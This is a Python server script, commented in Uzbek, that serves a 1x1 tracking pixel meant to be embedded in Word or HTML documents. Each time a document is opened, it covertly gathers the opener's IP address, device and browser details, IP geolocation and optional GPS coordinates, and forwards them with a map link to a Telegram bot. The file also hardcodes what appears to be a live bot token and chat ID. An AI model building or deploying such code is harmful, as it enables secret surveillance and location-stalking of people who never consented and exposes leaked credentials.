#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Tunnel uchun oddiy server: /api/img?doc=... so'rovini Telegramga yuboradi.
Ishlatish: TG_TOKEN=... TG_CHAT_ID=... python3 server.py
"""
import os
import json
import re
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse, parse_qs
from datetime import datetime, timezone, timedelta

TOKEN = os.environ.get("TG_TOKEN", "9146516665:AAFx6i529rsdHNow20Dqf1CK-kyR6ZetGJw")
CHAT_ID = os.environ.get("TG_CHAT_ID", "9155041388")

# 1x1 shaffof GIF (42 bayt, tekshirilgan)
GIF = bytes.fromhex(
    "47494638396101000100800000000000ffffff21f90401000000002c000000000100010000020144003b"
)

UZT = timezone(timedelta(hours=5))
VERSION = "3.0"  # xabar formati versiyasi (deploy tekshiruvi uchun)

# Oxirgi Telegram yuborish natijasi (debug uchun)
LAST_TG_RESULT = "hali yuborilmagan"


def format_dms(lat, lon):
    """O'nli kasrni daraja-miniya-sekundga aylantirish: 14.5995 -> 14°35'58.2"N 120°59'02.4"E"""
    if lat is None or lon is None:
        return "?"

    def dms(v, is_lat):
        hemi = ("N", "S") if is_lat else ("E", "W")
        idx = 0 if v >= 0 else 1
        v = abs(v)
        d = int(v)
        m_f = (v - d) * 60
        m = int(m_f)
        s = (m_f - m) * 60
        return f"{d}\u00b0{m:02d}'{s:04.1f}\"{hemi[idx]}"
    return f"{dms(lat, True)} {dms(lon, False)}"


def get_ip_geo(ip):
    """IP bo'yicha joylashuv (bepul API, kalitsiz)."""
    try:
        with urllib.request.urlopen(f"https://ipapi.co/{ip}/json/", timeout=4) as r:
            g = json.loads(r.read())
            city = g.get("city") or "?"
            country = g.get("country_name") or "?"
            lat = g.get("latitude")
            lon = g.get("longitude")
            coords = f" {lat}, {lon}" if lat and lon else ""
            tz = g.get("timezone") or "?"
            isp = g.get("org") or "?"
            asn = (g.get("asn") or "?").split(" ")[0]
            return city, country, lat, lon, tz, isp, asn
    except Exception:
        return "?", "?", None, None, "?", "?", "?"


def parse_user_agent(ua):
    """User-Agent'dan qurilma, OS, brauzer ma'lumotlarini ajratish."""
    info = {"os": "?", "brauzer": "?", "qurilma": "?"}
    ua_l = ua.lower()

    # 1) MS Office / Word (boshqa tekshiruvlardan oldin!)
    if "ms-office" in ua_l or "msoffice" in ua_l:
        info["os"] = "Windows (Word ichida)"
        info["brauzer"] = "Microsoft Word"
        info["qurilma"] = "Kompyuter"
        return info

    # 2) Operatsion tizim
    if "windows nt 10.0" in ua_l:
        info["os"] = "Windows 10/11"
    elif "windows nt 6.3" in ua_l:
        info["os"] = "Windows 8.1"
    elif "windows nt 6.2" in ua_l:
        info["os"] = "Windows 8"
    elif "windows" in ua_l:
        info["os"] = "Windows (eski)"
    elif "android" in ua_l:
        info["os"] = "Android"
    elif "iphone" in ua_l or "ipad" in ua_l:
        info["os"] = "iOS (iPhone/iPad)"
    elif "mac os x" in ua_l or "macintosh" in ua_l:
        info["os"] = "macOS"
    elif "linux" in ua_l:
        info["os"] = "Linux"
    else:
        info["os"] = "Noma'lum OS"

    # 3) Brauzer
    if "edg/" in ua_l:
        info["brauzer"] = "Edge"
    elif "chrome/" in ua_l:
        info["brauzer"] = "Chrome"
    elif "firefox/" in ua_l:
        info["brauzer"] = "Firefox"
    elif "safari/" in ua_l:
        info["brauzer"] = "Safari"
    elif "curl/" in ua_l:
        info["brauzer"] = "cURL"
    elif "go-http-client" in ua_l:
        info["brauzer"] = "Go HTTP client"
    else:
        info["brauzer"] = "Boshqa"

    # 4) Qurilma turi
    if "mobile" in ua_l:
        info["qurilma"] = "Mobil"
    elif "ipad" in ua_l or "tablet" in ua_l:
        info["qurilma"] = "Planshet"
    elif "windows" in ua_l or "mac os x" in ua_l or "macintosh" in ua_l:
        info["qurilma"] = "Kompyuter"
    elif "linux" in ua_l:
        info["qurilma"] = "Kompyuter (Linux)"
    else:
        info["qurilma"] = "Noma'lum"

    return info


class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        global LAST_TG_RESULT
        u = urlparse(self.path)
        # Debug endpoint: env holatini va oxirgi Telegram natijasini ko'rsatish
        if u.path == "/api/debug":
            info = (
                f"VERSIA={VERSION}\n"
                f"TOKEN_boshi={TOKEN[:15]}...\n"
                f"CHAT_ID={CHAT_ID}\n"
                f"PORT={os.environ.get('PORT')}\n"
                f"Oxirgi_TG_natija={LAST_TG_RESULT}\n"
            )
            self.send_response(200)
            self.send_header("Content-Type", "text/plain; charset=utf-8")
            self.end_headers()
            self.wfile.write(info.encode())
            return
        if u.path not in ("/api/img", "/"):
            self.send_response(404)
            self.end_headers()
            return

        # Xavfsizlik: doc parametrida faqat xavfsiz belgilar (Telegram/Word orqali
        # URL buzilishidan ham himoya)
        doc_raw = parse_qs(u.query).get("doc", ["hujjat"])[0]
        doc = re.sub(r"[^\w.\-\u0400-\u04FF ]", "", doc_raw)[:100] or "hujjat"
        ua = self.headers.get("User-Agent", "Noma'lum")[:300]
        ip = (self.headers.get("X-Forwarded-For") or "").split(",")[0].strip()
        if not ip:
            ip = self.client_address[0]
        lang = self.headers.get("Accept-Language", "N/A")
        referer = self.headers.get("Referer", "")[:200]

        # Brauzer (hujjat HTML bo'lsa JavaScript orqali) qo'shimcha ma'lumotlari
        def q(name, default=""):
            return re.sub(r"[^\w.,\-+ ]", "", parse_qs(u.query).get(name, [default])[0])[:60]

        gps = q("gps")           # "lat,lon"
        manba = q("src")         # "GPS" yoki "IP"
        aniqlik = q("acc")       # "150 m"
        nuqtalar = q("n")        # GPS nuqtalari soni
        device = q("dev")        # brauzer platformasi (navigator.platform)

        # User-Agent tahlili
        dev = parse_user_agent(ua)

        city, country, lat, lon, tz, isp, asn = get_ip_geo(ip)

        # GPS bo'lsa — o'sha koordinatalar, aks holda IP koordinatalari
        gps_lat = gps_lon = None
        if gps:
            try:
                parts = gps.split(",")
                gps_lat = float(parts[0])
                gps_lon = float(parts[1])
            except Exception:
                pass
        final_lat, final_lon = (gps_lat, gps_lon) if gps_lat is not None else (lat, lon)
        source = manba if manba else ("GPS" if gps_lat is not None else "IP")

        now = datetime.now(UZT)
        lines = [
            f"📱 Device: {device}" if device else "📱 Device: noma'lum",
            f"📄 Hujjat: {doc}",
            f"💻 Brauzer/OS: {dev['brauzer']} | {dev['os']} | {dev['qurilma']}",
            f"🖥 User-Agent: {ua[:120]}",
            f"🌍 Public IP: {ip}",
        ]
        if city != "?":
            lines.append(f"🌐 IP lokatsiya: {city}, {country}")
            if lat is not None:
                lines.append(f"🌐 IP koordinatalar: {lat}, {lon}")
        if final_lat is not None:
            lines.append(f"📍 GPS: {final_lat:.5f}, {final_lon:.5f}")
            lines.append(f"📡 Manba: {source}")
            if aniqlik:
                lines.append(f"🎯 Aniqlik: {aniqlik}")
            if nuqtalar:
                lines.append(f"📊 GPS nuqtalari: {nuqtalar}")
            dms = format_dms(final_lat, final_lon)
            lines.append(f"🧭 DMS: {dms}")
            lines.append(f"🗺 Xarita: https://maps.google.com/?q={final_lat},{final_lon}")
        lines.append(f"🕰 Vaqt zonasi: {tz}")
        lines.append(f"📶 Provayder: {isp} ({asn})")
        uz_months = ["yanvar", "fevral", "mart", "aprel", "may", "iyun",
                     "iyul", "avgust", "sentabr", "oktabr", "noyabr", "dekabr"]
        uz_days = ["yakshanba", "dushanba", "seshanba", "chorshanba",
                   "payshanba", "juma", "shanba"]
        date_str = (
            f"{uz_days[now.weekday()]}, {now.day}-"
            f"{uz_months[now.month - 1]}, {now.year}, "
            f"{now.strftime('%H:%M:%S')} (O'zbekiston standart vaqti)"
        )
        lines.append(f"🕒 Date: {date_str}")
        if lang and lang != "N/A":
            lines.append(f"🗺 Til: {lang}")
        if referer:
            lines.append(f"🔗 Manba: {referer}")

        msg = "\n".join(lines)

        # Telegramga yuborish (javobni ham saqlaymiz — log uchun)
        tg_status = "?"
        try:
            data = json.dumps({"chat_id": CHAT_ID, "text": msg}).encode()
            req = urllib.request.Request(
                f"https://api.telegram.org/bot{TOKEN}/sendMessage",
                data=data,
                headers={"Content-Type": "application/json"},
            )
            resp = json.loads(urllib.request.urlopen(req, timeout=8).read())
            tg_status = "OK" if resp.get("ok") else f"ERROR: {resp}"
        except Exception as e:
            tg_status = f"EXCEPTION: {e}"
        LAST_TG_RESULT = tg_status
        print(f"Telegram: {tg_status} | chat_id={CHAT_ID} | doc={doc} | ip={ip}")

        # 1x1 GIF qaytarish
        self.send_response(200)
        self.send_header("Content-Type", "image/gif")
        self.send_header("Content-Length", str(len(GIF)))
        self.send_header("Cache-Control", "no-store, no-cache, must-revalidate")
        self.send_header("Pragma", "no-cache")
        self.end_headers()
        self.wfile.write(GIF)

    def log_message(self, fmt, *args):
        pass  # jim (stdout'da o'zimiz yozamiz)


if __name__ == "__main__":
    port = int(os.environ.get("PORT", "8000"))
    print(f"Server {port}-portda ishlayapti...")
    # ThreadingHTTPServer: bir nechta so'rovni parallel qayta ishlaydi
    # (bepul rejimda birinchi so'rov "uyg'onish" vaqtini kamaytiradi)
    ThreadingHTTPServer(("0.0.0.0", port), Handler).serve_forever()
